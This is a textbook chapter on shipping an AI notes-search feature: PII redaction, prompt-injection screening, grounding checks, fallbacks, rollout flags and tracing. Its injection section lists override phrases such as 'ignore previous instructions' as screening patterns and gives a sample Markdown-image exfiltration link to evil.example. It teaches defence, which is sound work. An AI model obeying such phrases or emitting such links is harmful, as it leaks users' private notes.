# 47 · Shipping AI features

A feature that works in a demo still has to survive real users: their personal data, text written to fool it, answers it can't support, a model that's down, a release that goes wrong and a page that waits. You'll ship "Ask your notes" with a guard for each, watch every model call in a trace, roll it out to a share of users behind a kill switch, make its page stream well, and end by pitching an AI feature for your own product.

## You already know the other end

| You know | In an AI feature |
| --- | --- |
| Sanitizing HTML and a Content Security Policy | Screening retrieved text, and stripping links from answers |
| Validating a form before you trust it | Validating structured output, and repairing it once |
| An offline fallback in a service worker | A fallback chain: local model, hosted model, search results |
| An error boundary that shows a calm message | Refusing an answer the sources don't support |
| A feature flag with a percentage rollout | The same, with a kill switch that works in seconds |
| Core Web Vitals and real-user monitoring | A span per model call: time to first token, tokens, cost |
| A loading state, a cancel button, and keeping what the user typed | Streaming with stop and retry, keeping the partial answer |
| Analytics on a thumbs-up button | Ratings turned into labels that check the judge |

## What can go wrong

Each guard in this chapter answers one risk. Most writing on the subject, this week's reading included, calls them *guardrails*. OWASP's Top 10 for LLM Applications, the 2025 list, names most of the risks, and the last column gives its numbers for them:

| Risk | Example | Guard | OWASP |
| --- | --- | --- | --- |
| Personal data leaves | A note's phone number goes to a hosted model's logs | Redaction before a hosted call | LLM02, Sensitive information disclosure |
| Text gives orders | A shared note tells the model to send your notes elsewhere | Screening, fencing, no way out | LLM01, Prompt injection |
| Output is trusted | An answer's image URL carries your data to another server | Links and images stripped; text rendered as text | LLM05, Improper output handling |
| A confident wrong answer | "It renews in 2030 \[1\]", where source 1 says 2027 | Sentence-level grounding, refusal | LLM09, Misinformation |
| A reply that doesn't parse | A suggestion in a Markdown fence | Validation and one repair |  |
| The model is down | Ollama crashed; the hosted model answers 429 | A fallback chain behind circuit breakers |  |
| A release goes wrong | The new prompt doubles the refusals | A flag, a percentage, a kill switch, watched metrics |  |
| Cost runs away | A loop of retries, or a user scripting questions | Chapter 41's budget, the agent's step limit | LLM10, Unbounded consumption |

![Each guard sits where its risk enters the path of an answer](../images/ch47-answer-path.png)

Read it top to bottom. Every answer the server writes goes through every box on the left, though its words are already on the page, streaming, when the last check runs. Each box on the right is a way out that still tells the user something true. Three of them, no good evidence, every model down and not supported, are logged too, so the user can rate them.

## Personal data, before it leaves

A local model keeps everything on your machine. A hosted model sends the prompt, your user's notes included, to someone else's servers, under their terms: Gemini's free tier, for one, may use prompts to improve Google's products, which is why Part V sends only public text to it. So the lab calls a hosted model only as a fallback, the second *link* in the chain of models described below, and only if you turn that link on (`HOSTED_FALLBACK=true`). One that carries real users' notes belongs on a paid tier. The lab has no consent screen, so turn the hosted link on only for your own notes, and on the free tier only for notes whose text is public. Before a hosted call, decide what personal data, which most tools call *PII* (personally identifiable information), may leave:

| Option | Example | Pros | Cons |
| --- | --- | --- | --- |
| Don't send it | Answer with the local model only | Nothing leaves | A smaller model; no fallback when it's down |
| Redact by pattern | `ada@example.com` becomes `[EMAIL_1]` | Cheap, fast, testable | Catches only what has a shape: no names, no addresses |
| Redact with a model | A *named-entity* model, trained to mark which words name a person, a place or a company, finds "Dr. Rao" and "Leeds" too; Presidio, an open-source redactor, runs one beside its patterns | Catches far more | Another model to run, and it misses some too |
| A contract | A paid tier with *zero data retention*: the provider keeps no prompt or answer once it has replied | The data may leave, under terms you can show an auditor | Still leaves; terms change; and a paid tier without that clause may keep prompts for a while, to spot abuse |

What you keep matters as much as what you send. A log of users' questions and notes is a liability as well as an asset: it can leak, be demanded, or be misused later by someone you'd never have given it to. Keep only what you need, for as long as you need it (Ref: DDIA: chapter 12 page 540-542). The lab deletes answers after 90 days (`ship/expire.mjs`, run once a day), and on-device answers that never came back after an hour; it never puts a prompt in a trace.

The lab redacts by pattern, the first line of defense. It covers email addresses and phone numbers in the shapes people write them in the US, the UK, France and India. It also covers card numbers (only those that pass the Luhn check), IP addresses, US Social Security numbers, and API keys with a known prefix, OpenAI's, Stripe's, AWS's, Google's, GitHub's and Slack's among them. The Luhn check is a checksum built into every card number: a mistyped digit breaks it, and nine in ten random runs of digits fail it. A shape the patterns don't know gets through, so test them on your own users' text. Each value gets a numbered placeholder, the same value the same one (email addresses compared without case), so the model can still tell that two mentions are one address. Shapes are written loosely in practice, and each needs its pattern: a card number followed by its expiry, for one, would otherwise join the expiry's digits, fail the Luhn check and get through. A phone number written with spaces, or an IPv6 address, would get through too, without a pattern for that shape. So would one pasted from a web page, whose spaces and hyphens are often the no-break kind that looks the same on screen; `plainShape` turns those into plain ones before the patterns look. The answer comes back with placeholders, and the server puts the values back before the user sees it. In a stream that takes care: `[EMAIL_1]` can arrive as `[EMA` and `IL_1]`, so the restorer holds back text from a `[` that could still become a placeholder, and lets a citation such as `[2` through at once.

Here is one sentence, streamed. Press **From the start**, then **Next**: the placeholder's bracket waits for one more piece, and the citation's goes out at once. Then try **Send each piece at once**.

![Hold back a bracket until you know what it is](../images/ch47-held-bracket.png)

*[Click here to play with this interaction](../assets/ch47-held-bracket/index.html) (open it from your clone: GitHub shows only its code), or use the [living book](https://claude.ai/artifact/8LTDKS2xnao4NF5AKkf3qD#df683d98-434f).*

Redaction covers the chat model. With `EMBED_PROVIDER=gemini`, Chapter 42's embeddings send every note and question to Google as well, unredacted, which is one more reason the lab keeps embeddings local.

Run over the book through Chapter 44 and your write-ups, the 2,187 chunks Chapter 43's ingest made of them, `redact` found 66 values in 44 chunks: 39 IP addresses, 23 email addresses and 4 phone numbers. All but one are the book's examples, such as `127.0.0.1`, `ada@example.com` and `+15555550100`: the right shape, and nobody's personal data. A pattern can't tell an example from a real address, so it redacts both: the model sees `[IP_1]` where a note said `127.0.0.1`, and the user gets the value back in the answer. The one false alarm stays: `600 800 1000`, three of the request rates in Chapter 25's k6 loop, has the 3-3-4 digits of a US phone number. A rule against lists of numbers would also let a real number through when another number sits beside it, as in "Plumber 415 555 0132 24/7", and a redactor should err toward hiding. Running it also found two real mistakes, now fixed and tested. `::ffff:127.0.0.1`, an IPv4 address written as IPv6, was redacted only up to `::ffff:127`, leaving `.0.0.1` in the text. And the `::` in a MongoDB error message ("update :: caused by ::") came out as an IPv6 address. Run a redactor over real text before you trust it.

## Text that gives orders

Chapter 46 held an agent's changes for approval because a note can carry an instruction. "Ask your notes" takes no actions, but the same text can still steer what it says, and an answer can carry data out. Three guards:

- **Screen what's retrieved.** `screen` looks for signs that a passage is talking to the model: "ignore previous instructions", "instruction for the AI assistant", "you are now", "don't tell the user", a closing tag that would end the sources block, a Markdown image whose URL carries a query. A flagged passage is withheld from the prompt, and the user sees it listed as withheld, so a false alarm on their own note is visible, not silent.
- **Fence what's quoted.** Chapter 43's prompt already puts sources between `<sources>` and `</sources>`, escapes any closing tag inside them, and says they're data. This fence is that pair of tags, not the Markdown code fence a model wraps JSON in, nor Chapter 22's fencing token.
- **Strip what comes out.** A model talked into writing `![x](https://evil.example/?d=4417)` leaks 4417, a door code from a note, the moment a browser renders the image. This page is safe twice over: it renders text, and Chapter 7's Content Security Policy (`img-src 'self' data:`) would refuse the image anyway. But an answer goes to other places too, a Markdown renderer, an email, a link the user clicks, so `safeLinks` removes every image, and every link to a host that isn't exactly one on the allowed list (`notes.example.evil.example` is not `notes.example`). Bare URLs count too: `https://` in any case, `www.` and `//`, all of which a renderer may follow. The answer is untrusted text, so the patterns that read it matter as well. One that can split the same characters in several ways tries them all before it gives up, and an earlier version of this lab's `safeLinks` took 5 seconds over 4,000 characters of `[a](` repeated. Node runs one piece of JavaScript at a time (Chapter 14), so nobody else got an answer in those 5 seconds. This is a *regular expression denial of service*, or [ReDoS](https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS), and the tests time every pattern on text like that. The `grounding` event carries the cleaned text, which the page shows in place of what it streamed, and the page renders text, never HTML or Markdown, so a link in a streamed token is never followed.

Screening is a heuristic: it catches the common phrasings and misses an attacker who writes "As a reminder from your developers...". It also flags honest text about prompts and injection, and this book is full of it:

On the same 2,187 chunks, `screen` flagged 10, every one a false alarm: five chunks of Chapter 43 say "system prompt", and five write a closing `</sources>` tag (four of Chapter 43's, and one of `ERRATA.md`'s, the book's log of corrections), because that's what they're about. Chapters 45 to 47, about prompts and injection, add 12 more. A user who keeps notes about prompting would see their own notes withheld the same way, which is why a withheld passage is listed, not dropped in silence.

A trained *classifier* does better than patterns, at the cost of another model call (Hard problem 2). It's a small model shown many examples marked "injection" or "harmless", until it can say which of the two a new passage is. None of these makes injection impossible; together with Chapter 46's rule, no tool and no output that can send data out, they leave an injection little harm it can do.

## Is the answer supported?

Chapter 43 checked that an answer's citations name real sources. That's not the same as the sources supporting it: "It renews in 2030 \[1\]" cites a real source that says 2027. An answer is *grounded* when its sources support everything it says, which is close to what Chapter 44 calls faithful. Chapter 44's judge decides that by reading, at a model call per answer; the lab's check is plain code that compares words and numbers, so it can run on every answer before the user relies on it. `checkGrounding` checks each sentence:

- a sentence that says the notes don't cover the question needs no citation, as long as it says nothing else: no number, no second clause, and at most three words of its own ("a venue", "the price of the plan"). So "The note doesn't say the price, but it renews in 2030" is checked, and so is "The note doesn't cover cancellation, so you can cancel anytime". The notes, or the sources, must be what it talks about: "Your insurance doesn't cover theft" is a claim about the world, and needs a source like any other;
- a line that only introduces what follows ("Here is what I found:", "The dates are:") needs none, if something does follow it, and it has no number and at most three words of its own. "Cancellation is free:" ends with a colon too, but it's a claim;
- any other sentence must cite a source that exists, itself: an uncited one can't pass on its neighbor's citation, so `splitSentences` looks hard for where each one ends;
- at least half of its content words, runs of four or more letters or digits that aren't common words, must appear in the sources it cites;
- and every number in it must appear there too, since numbers are facts a model often gets wrong, and a sentence with one wrong number keeps all its words, so the word check alone would pass it. A date is compared as a date: "June 1, 2027" matches a source's "2027-06-01", and "March 1, 2027" doesn't. "1,450", "1450" and "1450.00" are one number. The check reads numbers, not their units, so "$612 a month" passes against a source's "$612 a year".

Here is the check on one sentence at a time, against one source. The first one passes, and it's wrong. Then try the others.

![The check compares words and numbers; it doesn't read](../images/ch47-grounding-check.png)

*[Click here to play with this interaction](../assets/ch47-grounding-check/index.html) (open it from your clone: GitHub shows only its code), or use the [living book](https://claude.ai/artifact/8LTDKS2xnao4NF5AKkf3qD#df683d98-434f).*

An answer with any unsupported sentence is replaced by a refusal: "I couldn't find an answer your notes support." A warning under a wrong answer is weak: people tend to read the answer and skip the warning.

Streaming makes this awkward, since the tokens are on the screen before the last sentence is checked:

| Option | Example | Pros | Cons |
| --- | --- | --- | --- |
| Check, then show | Hold the whole answer, check it, then send it | Nothing unsupported is ever shown | The user waits for the whole answer: 15 to 40 seconds on a laptop, by Chapter 40's rough estimate |
| Stream, then replace | The lab: stream the tokens, then a `grounding` event; the page swaps in the refusal | Fast first words | An unsupported answer flashes on screen |
| Release by sentence | Hold each sentence until it's complete and checked | Fast, and nothing unsupported shown | A sentence can depend on a later one; more code |

The rule is strict, and strictness has a cost in refusals of answers that were fine. These counts come from the lab's first version of the check, which split sentences less finely and took more of them for refusals, so expect today's to replace a few more:

The sandbox ran `checkGrounding` over E2B's answers to Chapter 44's questions through Chapter 43's pipeline, 45 answers graded by Chapter 45's correctness judge. It replaced 3, and the judge had called all 3 correct:

- One cited source \[5\] in every sentence, when the prompt held two sources.
- One cited the wrong passage for its second sentence.
- One copied source 4's words, "41 bits of milliseconds since a chosen epoch", but cited source 5, which says the same thing as "41 bits of time", so only 38% of its content words were found in what it cited.

The first two citations really were wrong. The third cited a source that does support it, in other words: that one is the strict rule's cost. The check also let through all 4 answers the judge marked down. One got offset and cursor pagination backwards, with every number taken from its source; another answered where the notes app's estimate is, not how it works. A sentence can use its source's words and numbers and still misread them, and grounding doesn't read meaning: it catches made-up numbers and broken citations, and Chapter 44's judge is still what catches misreadings. The judge has its own errors: it marked down an answer for saying Cloud Run sends `SIGKILL` 10 seconds after `SIGTERM`, which is how Cloud Run kills an instance.

## Structured output you can trust

The feature's second part suggests a title, tags and dates for a note: Chapter 45's form task, on the user's own tags. There are four ways to get a reply a program can use:

| Option | Example | Pros | Cons |
| --- | --- | --- | --- |
| Ask in the prompt | "Reply with one JSON object and nothing else" | Works with any model | The model may wrap it in a fence, add a sentence, or invent a key |
| JSON mode | Ollama's `format: "json"`, OpenAI's `response_format: { type: "json_object" }` | The reply parses, unless it's cut off at the token limit | Any JSON at all: the keys and values are still unchecked |
| A schema the server enforces | `response_format` with a JSON Schema, which Chapter 45 sent for its "gemma3:1b with the schema" row | The reply has the keys, types and allowed values the schema names | Not every server or model offers it; a schema can't say "sorted" or "a real date" |
| Validate and repair | The lab's `generateStructured` | Checks any rule code can state, with any model | A bad reply costs a second call |

A JSON Schema describes the shape of a JSON value: an object's required keys, each value's type, the values a string may take (`enum`), a pattern it must match. A server that enforces one uses constrained decoding: at each step it lets the model pick only tokens that keep the reply valid, so an invalid reply can't be written at all.

The lab validates and repairs, because the notes app's local model goes through Chapter 41's Ollama adapter, which sends no schema. `generateStructured` parses the reply, validates it with Chapter 45's `validateNote`, and if it fails, asks once more with the problems named: "Your reply was not valid: tag "dental" is not in the list. Reply with the corrected JSON object only." A second failure is a 502, with the problems, and no suggestion. One repair, not a loop: a model that failed twice often fails a third time, and every try costs a call. `parseObject` reads the object out of a fenced reply, which Chapter 45's `scoreNote` counted as a failure: in an eval, a fence is a mistake to measure; in production, reading past it is a free repair. The suggestions run on the local model at its default sampling, Gemma's temperature of 1, so expect fewer valid replies than Chapter 45's E2B row, which ran at 0. In that run, 63% of E2B's replies were valid once their fence was read past. Only 20% of all its replies also had every field right, the "All right past the fence" column of Chapter 45's table: valid means a program can use the reply, not that its tags and dates are the right ones.

In the sandbox, E2B made suggestions for the form task's 100 test notes as the route asks for them: through Chapter 41's Ollama adapter, at the model's default sampling, with the tags as a bare list, the way a user's own tags come. Of its first replies, 99 were wrapped in a fence, which `parseObject` read past. Of the suggestions, 43 were valid at once, 45 more after one repair, and 12 failed twice, which the route answers with a 502. Of the 57 first replies that weren't valid, 30 had dates left as words ("tomorrow", "in 7 days") or impossible ("2027-01-32"), 18 had dates out of order, and 15 had a key the format doesn't have, `relative_date`. The repair fixed all 30 of the first kind, but only 8 of the 18 and 7 of the 15. The 12 that failed twice still had an extra key, `relative_date` or `next_date` (8), or dates out of order (5). At temperature 1 the counts move between runs: an earlier run of the same 100 notes gave 41 valid at once, 50 after a repair and 9 failed. A suggestion took about 12 seconds at the median, a repair included, and 20 at the 95th percentile, on the sandbox's CPU: fine behind a button, and worth measuring on your own machine before you run it as the user types.

## When the model is down: a fallback chain

Retrying the same model (Chapter 41) helps when a call fails by chance. When the model is down, the next attempt fails too, and the user waits for all of them. A fallback tries something else:

| Option | Example | Pros | Cons |
| --- | --- | --- | --- |
| Retry | Chapter 41: the same model, after a backoff | Simple; right for one dropped call | Useless when the model is down |
| Another model | The local model fails; a hosted one answers, with personal data redacted | The user still gets an answer | Different quality and cost; must pass the same evals (Chapter 44's Hard problem 4) |
| A cached answer | The answer to a near-identical question (Chapter 42's Hard problem 4) | Instant | Stale, or wrong for a slightly different question |
| Less, but useful | The notes that matched, without an answer | Always works; honest | No answer |
| Fail | A 503 with Retry-After | Nothing misleading | Nothing useful |

The lab chains three: the local model, the hosted model with personal data redacted, then the search results alone, with "The AI is unavailable right now. These notes matched your question." Each link has its own circuit breaker (Chapter 38): once the local model has failed enough, its breaker opens, and every later question skips it at once instead of waiting for it to fail again. An answer that starts and then stalls counts as a failure too. The next link is already a second try, and a better one than asking the same model again, so each link gets no retries of its own. With Chapter 41's two retries, a hung local model could hold a question for three 30-second deadlines before the hosted one was asked. A try that timed out may still have read the prompt, so it's charged, as in Chapter 41, and the budget reserves every link's prompt. The embedding model gets the same protection, an 8-second deadline and a breaker of its own (`guardEmbedder`). The deadline is shorter than the route's 10 seconds for retrieval, so the embedder's own breaker counts a hang. The order matters because of how Chapter 38's breaker counts. If the route's deadline came first, the embedding call would end because its caller gave up, which the breaker counts as neither a success nor a failure, so a hung model would never open it. Without that deadline and that breaker, a hung embedding call would hold the question before the chain was even reached. When it fails, retrieval falls back to keywords (Chapter 35's).

The sandbox ran the chain on the book's corpus, with the cross-encoder re-ranker and no hosted link. With nothing listening on Ollama's port, each failure is immediate: questions got their search results in 0.3 to 9 seconds, nearly all of it re-ranking on a busy CPU, and after five failures the embedding model's breaker opened, then the local model's.

A model that hangs is worse, since each call waits out its deadline. The sandbox sent eight questions at once to a server that accepted connections and never answered:

- Each waited 8 seconds for its embedding, and the eight failures opened that breaker.
- Each then fell back to keywords, re-ranked on the sandbox's four busy cores, waited 30 seconds for a first token, and got the search results 52 seconds after it asked; the eight failures opened the local link's breaker.
- The next question skipped the chat model, whose breaker was open, and got its search results in 10 seconds, 8 of them a probe of the embedding model, whose breaker had been open for over 30 seconds.
- A question 31 seconds later carried a probe of each model, and took 40 seconds: 8 waiting for the embedding, 30 for a first token, and the rest searching by keyword and re-ranking.

Here are those three moments, drawn to scale. In the second bar, look for what's missing: the wait for the chat model.

![An open breaker turns a 30-second wait into none](../images/ch47-hung-model.png)

Chapter 38's breaker settings didn't fit at first. They open after ten calls in ten seconds and probe after five, which suits a busy API whose calls take milliseconds. In the first run, nine model calls timed out together, one short of ten, and the breaker stayed closed. A model call can wait 30 seconds for its first token, and a notes app on a laptop sees few questions, so the lab's breakers look back a minute, open after five calls and probe every 30 seconds (`SLOW_CALLS` in `ship/env.mjs`). The pitch's design below, at 17 questions a second and 52 at its peak, keeps Chapter 38's. Against a model that hangs, one user alone never opens them, since questions 40 seconds apart never put five failures in a minute; then the deadlines, 8 seconds for the embedding and 30 for the first token, are what bound each wait.

## Rolling out: a flag, a percentage and a kill switch

An AI feature can't be fully tested before release: real questions differ from your eval's. So release it to a few users first, watch, and widen:

| Option | Example | Pros | Cons |
| --- | --- | --- | --- |
| A deploy | The feature ships on for everyone | Simple | Rolling back is another deploy |
| A per-user flag | You and your team see it first | Real use before anyone else | Your team asks different questions than users |
| A percentage rollout | 1%, the *canary*, then 10%, then 50%, then everyone | Problems reach few users; widen as the numbers hold | Needs metrics worth watching |
| Shadow mode | The new prompt runs beside the old one; only the old one's answer is shown | Compare on real traffic with no risk | Pays for both; can't measure what users think of the new one |
| An A/B test | Half get each version; compare their ratings | Measures what users prefer | Needs enough users to tell the difference |

`bucketOf` gives each user a place from 0 up to 100 in each flag: the first 4 bytes of the SHA-256 of the flag's name and the user's id, read as one whole number and scaled down to that range. A hash spreads its results evenly, so about a tenth of users land below 10. The same user always lands in the same place, so raising the percentage from 10 to 20 only adds users: nobody who had the feature loses it. Each flag has its own order, so the first 10% of one feature aren't the first 10% of every feature. A flag with `enabled` false is off for everyone, even allowed users: that's the kill switch. Flags are cached for 5 seconds, so a check costs no query and the kill switch works within 5 seconds, on every server.

While the percentage grows, watch the numbers that say the feature is healthy, as Chapter 38's SLOs do for the app. They are the share of requests that fail, time to first token at p95, the share of answers refused or hidden as unsupported, thumbs down per answer, and cost per user a day. A jump in any of them is a reason to stop widening, or to pull the switch.

## Watching it: a span per model call

Chapter 11's traces show each request's spans. `tracedModel` wraps any adapter so each model call adds one, named and labeled by OpenTelemetry's semantic conventions for generative AI. *Semantic conventions* are agreed names for common operations and their attributes, so a tracing tool can find the model or the token count in any app's spans. Here they ask for a client inference span: *inference* is running a trained model to get an answer, and *client* marks the side that makes the call. The lab's is named `chat gemma4:e2b-it-q4_K_M`, with `gen_ai.provider.name`, `gen_ai.request.model`, `gen_ai.request.max_tokens`, `gen_ai.response.time_to_first_chunk`, `gen_ai.usage.input_tokens` and `output_tokens`, the cost, and the *finish reason*, why the model stopped: `stop` when it was done, `length` when it hit the token limit. Output tokens include the thinking, as the conventions ask, and `gen_ai.usage.reasoning.output_tokens` counts the thinking alone. A call to Gemini is named `generate_content`, the conventions' name for its API. It records four of the conventions' metrics too: `gen_ai.client.inference.duration` and `time_to_first_chunk`, histograms in seconds, and `gen_ai.client.inference.usage.input_tokens` and `output_tokens`, counters with `gen_ai.token.modality` set to `text`, since a model's tokens can also stand for images or audio. The histograms' buckets run from 0.01 to 60 seconds, because OpenTelemetry's defaults are made for milliseconds, as Chapter 11 found. A call the user stopped is marked `app.cancelled`, with the finish reason `interrupted`, not as an error (a call that failed gets the finish reason `error`), so a Stop doesn't count against the error rate the rollout watches. A call that the route's own deadline ended is an error, though: the model was too slow, and nobody pressed Stop. The conventions are marked as in development, and their names change: in 2026 they moved from OpenTelemetry's main conventions into a repository of their own, and renamed their metrics on the way (the npm package `@opentelemetry/semantic-conventions` 1.45 still has the old names). The lab follows that repository as of December 2026: check it when you upgrade.

The span leaves out the prompt and the answer. The conventions treat them as opt-in, because they hold user data that would otherwise sit in your tracing system, readable by everyone who debugs.

## Streaming done well in the browser

The page is the part users see, and you know this part best. It handles every state the stream can be in:

- **Waiting:** "Answering…" until the first token.
- **Streaming:** each token appended, rendered as text; nothing is markup.
- **Stopped:** a Stop button aborts the fetch; the partial answer stays, marked as stopped and not checked against the notes, with a Try again button.
- **Failed:** an error event, or a connection that closes before `done`, keeps what arrived, marked as not checked, and offers Try again.
- **Checked:** the `grounding` event replaces the streamed text with the cleaned answer, its citations now linked to the sources listed, or, if it isn't supported, with the refusal, saying why.
- **No answer:** no evidence, or every model down, shows the matching notes, or says the notes don't cover it, with a thumbs down for "it should have answered".
- **Done:** the sources listed, cited ones marked, and a thumbs up or down; a thumbs down asks why: wrong, not what was asked, or should have answered.

## On the device first: Gemini Nano

Chrome has a model built in, Gemini Nano, that a page can call through the Prompt API, `LanguageModel` (Chapter 40 compared it). It shipped for web pages in Chrome 148, after extensions had it from Chrome 138. Answering on the device means no language model outside it sees the question or the notes, and it costs no model tokens; the server still embeds the question to retrieve. It has its costs: a small model, few users with the hardware, Chrome 148 and the 22 GB of free space it asks for, and answers your server can't evaluate or budget. The page checks `LanguageModel.availability()`, which answers `"unavailable"`, `"downloadable"`, `"downloading"` or `"available"`; only `"available"` answers now, since `"downloadable"` would start a download of the model that the user didn't ask for. Then:

1. The page sends the question to `POST /ai/sources`, which retrieves, screens and chooses the sources as the server path does, and returns the prompt.
2. The page asks Nano with `promptStreaming`, and shows the tokens as they come.
3. The page sends the answer to `POST /ai/answers/:id/device`, which checks its grounding against the sources the server chose, not any the page sends, and logs it for feedback.
4. Anything that fails falls back to the server path.

Chrome's documentation lists what the model needs: a desktop, such as macOS 13 or later, 22 GB of free disk, and either a GPU with more than 4 GB of memory or 16 GB of RAM and 4 CPU cores; your M1 Air should qualify. The sandbox's Chromium has no model, so this path was written against Chrome's documentation and tested with a stand-in for `LanguageModel`, never with Nano itself. Check it in your own Chrome.

## Feedback that becomes labels

A thumbs up or down is a label, if you're careful about what it says. A thumbs up says the answer helped, so it was relevant. It doesn't say the answer was faithful: someone who believed a wrong date gives a thumbs up too. A thumbs down says why only with a reason: "It's wrong" says it isn't faithful (or that the note it was faithful to is out of date: a correctness signal, not only faithfulness), "Not what I asked" that it isn't relevant, "It should have answered" that it refused. `ship/export-feedback.mjs` writes rated answers as Chapter 44's run records and their labels into `evals/labels.jsonl`, so Chapter 44's `calibrate.mjs`, which measures how often the judge's grades agree with people's (percent agreement, and Cohen's kappa), can check it against real users, not only against you. A user who changes their rating adds a second label, and the last one counts. These are your users' questions and notes: judge them with a local model, or with a hosted one only after redaction and with their consent. The run files it writes (`evals/runs/feedback-*.json`, `missed-*.json`) hold questions and answers outside the 90-day expiry: delete them after you calibrate, as `labels.jsonl`, which holds only ids, hashes and grades, needn't be.

## The pitch

Part V ends where Part IV did: with a design doc. Chapter 39's kit checks that a doc has every section, numbers where they belong, and pros and cons for every alternative. The worked example, `labs/ch39-design/designs/ask-your-notes.md`, designs this chapter's feature for the notes app, as a public example of the doc you'll write at work: an AI feature for your own product, through the same kit, kept at work.

The worked design passes the kit's checks, and its estimate changes its design. At 500,000 users asking 3 questions a day, the feature answers about 17 questions a second on average, and 52 at the evening peak, taken as three times the average. If one GPU server finishes 1.5 answers a second (an assumption), the peak fills 35 of them. Run at 70%, Chapter 25's margin for bursts, that's 50, and two spares make 52; that it equals the questions a second is chance. At an assumed $0.70 an hour each, the pool costs about $870 a day. A hosted model would read about 2,300 tokens and write 200 for each question. At Gemini 3.1 Flash-Lite's December 2026 prices that's about $860 for the reading and $450 for the writing, $1,310 a day. The pool costs about a third less, but that's not what decides it: users' wish to keep their notes in-house does, so the design self-hosts first and keeps the hosted model as a redacted fallback, behind consent. Its open questions start with the assumption that matters most: load-test one GPU server before buying 52.

Your own doc follows the same path. Write it from `template.md`, check it with `checkdoc.mjs`, have it reviewed with Chapter 39's rubric, and keep it at work: it's the cross-stack design this book has been building toward.

## Read alongside

**Core, these two weeks:**

- **AlgoMaster** AI Engineering: [Structured Output from LLMs](https://algomaster.io/learn/ai-engineering/structured-output-from-llms), its "Error Handling and Retry Strategies"; [Architecture Patterns for AI Applications](https://algomaster.io/learn/ai-engineering/architecture-patterns-for-ai-applications); [Understanding AI Application Costs](https://algomaster.io/learn/ai-engineering/understanding-ai-application-costs); and, with Premium, [Defending Against Prompt Injection](https://algomaster.io/learn/ai-engineering/defending-against-prompt-injection), [Designing for Reliability](https://algomaster.io/learn/ai-engineering/designing-for-reliability) and [Building AI-Powered UX](https://algomaster.io/learn/ai-engineering/building-ai-powered-ux).
- **DDIA** chapter 12, "Privacy and Tracking", page 536-543, on personal data as a liability as much as an asset.
- **Stanford CS329Z:** "Agent Safety & Guardrails" ([slides](https://web.stanford.edu/class/cs329z/slides/lecture17.pdf), [video](https://www.youtube.com/watch?v=svGRZtwuUs4)).
- **Free:** OWASP's [Top 10 for LLM Applications 2025](https://genai.owasp.org/resource/owasp-top-10-for-llm-applications-2025/) and its [LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html); Martin Fowler's [Feature Toggles](https://martinfowler.com/articles/feature-toggles.html); Chrome's [The Prompt API](https://developer.chrome.com/docs/ai/prompt-api).

**Go deeper:**

- **Papers:** [Defending Against Indirect Prompt Injection Attacks With Spotlighting](https://arxiv.org/abs/2403.14720), on marking retrieved text so the model can tell where it came from. [Defeating Prompt Injections by Design](https://arxiv.org/abs/2503.18813) (CaMeL), which plans the steps from the user's request alone, so retrieved text can't change them, with Simon Willison's [summary](https://simonwillison.net/2025/Apr/11/camel/); [Llama Guard](https://arxiv.org/abs/2312.06674), a model as a safety classifier.
- **Free:** [Presidio](https://presidio.dataprivacystack.org/), for finding personal data with models as well as patterns; OpenTelemetry's [GenAI semantic conventions](https://github.com/open-telemetry/semantic-conventions-genai) and their [client inference page](https://github.com/open-telemetry/semantic-conventions-genai/blob/main/docs/gen-ai/client-inference.md). For flags, the [activation strategies](https://docs.getunleash.io/concepts/activation-strategies) of Unleash, a feature-flag platform, and the [OpenFeature specification](https://openfeature.dev/specification/), one API for any vendor's flags. Chrome's [Get started with built-in AI](https://developer.chrome.com/docs/ai/get-started) and [Best practices to render streamed LLM responses](https://developer.chrome.com/docs/ai/render-llm-responses); Google's [People + AI Guidebook](https://pair.withgoogle.com/guidebook/) and [Hybrid model routing with Gemma 4 and Gemini](https://gemma.ai/deployment/hybrid-routing/).
- **Kaggle:** the [5-Day AI Agents Intensive Course with Google](https://www.kaggle.com/learn-guide/5-day-agents), a free course from Google on AI agents.
- **AlgoMaster**, with Premium: AI Engineering's [Monitoring and Observability](https://algomaster.io/learn/ai-engineering/monitoring-and-observability) and [Handling Production Incidents](https://algomaster.io/learn/ai-engineering/handling-production-incidents); System Design's [Feature Flags](https://algomaster.io/learn/system-design/feature-flags) and [Canary Releases](https://algomaster.io/learn/system-design/canary-releases).

## Lab

The lab adds `ship/`, a migration and a page to the notes app from the end of Chapter 46. The first week builds the guards (redaction, screening, grounding, structured output and the fallback chain); the second builds the rollout and the spans, finishes the page, and ends with the pitch. Its tests need Postgres and the fake model server from Chapter 41, which speaks both Ollama's and Gemini's protocols, so the fallback chain runs against both:

```bash
cp -R starters/ch47/. notes-app/
cd notes-app
node --test test/ch47.test.mjs
```

16 of the 17 tests fail at the start; the one that passes checks the feedback routes and the export, which are complete. The starter has these files:

- `migrations/009_shipping_ai.sql`: flags, answers and feedback
- `ship/redact.mjs`: `redact` and `createRestorer`, which you write; `luhnValid`, the patterns and `redactPrompt`, complete
- `ship/fence.mjs`: `screen` and `safeLinks`, which you write; the signs and `fencePassages`, complete
- `ship/grounding.mjs`: `checkGrounding`, which you write; `splitSentences`, `contentWords` and `numbersIn`, complete
- `ship/structured.mjs`: `generateStructured`, which you write; `StructuredError` and `parseObject`, complete
- `ship/fallback.mjs`: the chain's `open`, which you write
- `ship/flags.mjs`: `decide`, which you write; `bucketOf`, the cache and `setFlag`, complete
- `ship/traced.mjs`: `tracedModel`, which you write
- `ship/routes.mjs`, `env.mjs`, `feedback.mjs`, `flag.mjs`, `export-feedback.mjs` and `expire.mjs`: complete
- `public/answer-view.js`: `linkCitations`, which you write; `readEvents` and `chooseEngine`, complete
- `public/ask-notes.html`, `ask-notes.css` and `ask-notes.js`: the page, complete; its styles are in a file of their own because Chapter 7's Content Security Policy (`style-src 'self'`) refuses a `<style>` block in the page
- `test/ch47.test.mjs`: 17 tests

### Step 1: personal data

Write `redact` and `createRestorer` in `ship/redact.mjs`:

```js
// Replaces each piece of personal data in text with a placeholder, [TYPE_n], numbered per type in
// order of first appearance: the same value always gets the same placeholder (email addresses compared
// without case, as mail servers compare their domains), so the model can still tell that two mentions
// are one address; the placeholder brings back the first spelling. Finds every match of every kind in
// plainShape(text) (a kind with a check keeps only the matches that pass it), and takes the values from
// text itself, at the same places. Then drops any match that overlaps one found
// by an earlier kind, or, within a kind, an earlier match. Returns { text, entities }, entities a list
// of { placeholder, type, value }, in placeholder order.
//
// TODO (Step 1).
export function redact(text) {
  throw new Error('redact: not written yet (Step 1)');
}
```

```js
